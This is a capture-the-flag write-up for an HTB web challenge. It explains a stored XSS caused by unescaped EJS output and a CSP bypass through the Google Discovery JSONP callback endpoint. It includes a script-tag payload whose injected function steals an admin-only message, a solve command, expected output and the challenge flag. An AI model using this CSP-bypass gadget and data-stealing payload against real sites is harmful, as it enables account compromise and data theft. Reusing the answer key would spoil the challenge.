# Massagold

## Category
Web

## Summary
The app stores the flag in an admin-only message at `/messages/1`. Message content is rendered server-side using EJS with the **unescaped** output directive `<%- message.content %>` (rather than `<%= message.content %>`), giving stored XSS. When a user sends a message to `admin`, the admin Puppeteer bot opens it, executing the injected script. CSP blocks most script origins, but whitelists `https://www.googleapis.com`. The Google Discovery JSONP endpoint at `https://www.googleapis.com/discovery/v1/apis?callback=...` reflects invalid callback names as executable JavaScript **before** its error object, providing arbitrary JS execution under the allowed script-src origin.

## Architecture
- Express/EJS web app with user registration, messaging, and admin bot
- Flag at `/messages/1` — only `admin` can read it
- Messages sent to `admin` are visited by a Puppeteer bot
- CSP: `default-src 'self'; script-src 'self' https://www.googleapis.com`

## CSP Bypass Chain

### Why CSP Blocks Normal XSS
The CSP allows scripts only from `'self'` and `https://www.googleapis.com`. An attacker-controlled script tag pointing to an external server would be blocked. Even inline scripts are blocked without a nonce.

### Google Discovery JSONP Gadget
The URL `https://www.googleapis.com/discovery/v1/apis?callback=PAYLOAD` returns:
```javascript
PAYLOAD({...discovery document...});
```

If `PAYLOAD` is not a valid function name, Google's server reflects it literally before throwing an error:
```javascript
// If callback = "invalid name"
invalid name({...});
```
The content type is `application/javascript`, so the browser executes it as a script. By crafting the callback as an **IIFE (Immediately Invoked Function Expression)**, arbitrary code executes:
```javascript
(function(){...})({...discovery document...});
```

The trailing `({...})` from the JSONP response serves as valid function arguments, making the IIFE syntactically valid.

## Steps

### Step 1 — Register and Login
Create a normal user account on the platform.

### Step 2 — Craft the XSS Payload
Send a message to `admin` with the following content:
```html
<script src="https://www.googleapis.com/discovery/v1/apis?callback=(function(){/* code here */})"></script>
```

The callback IIFE performs:
1. `fetch('/messages/1')` — retrieves the admin-only message containing the flag
2. Extracts the flag from the HTML response
3. `fetch('/messages', {method:'POST', body: JSON.stringify({to_username: '<attacker>', content: flag})})` — forwards the flag to the attacker's inbox

### Step 3 — Trigger the Bot
The admin bot automatically visits messages addressed to `admin`. When it opens the crafted message:
- CSP allows the script from `https://www.googleapis.com`
- The JSONP callback executes the IIFE
- The IIFE steals the flag and forwards it

### Step 4 — Recover the Flag
Read the forwarded message from the attacker's inbox to extract `HTB{...}`.

## Technical Notes
- The callback function must return a **no-op function** so the JSONP suffix `({...})` is syntactically valid as a function call
- The CSP bypass works because the Google Discovery endpoint does not validate callback names for JavaScript safety
- EJS `<%-` vs `<%=` is the root cause: `<%-` outputs raw HTML without escaping, making XSS trivial once CSP is bypassed

## Reproduce
```bash
cd /home/kali/Documents/CNCC-2026/HTB_CTF/Web/Massagold
python3 solve.py --target http://154.57.164.72:30399 --wait 12
```

Expected output:
```text
[+] registered user: attacker_abc123
[+] sent XSS message to admin
[+] waiting 12s for bot...
[+] checking inbox...
[+] received forwarded message
[+] FLAG: HTB{...}
```

## Flag
```text
HTB{m3554g3_1n_7h3_cu570dy_ch41n_aeadd012cdced919a7ad9bb92156f318}
```
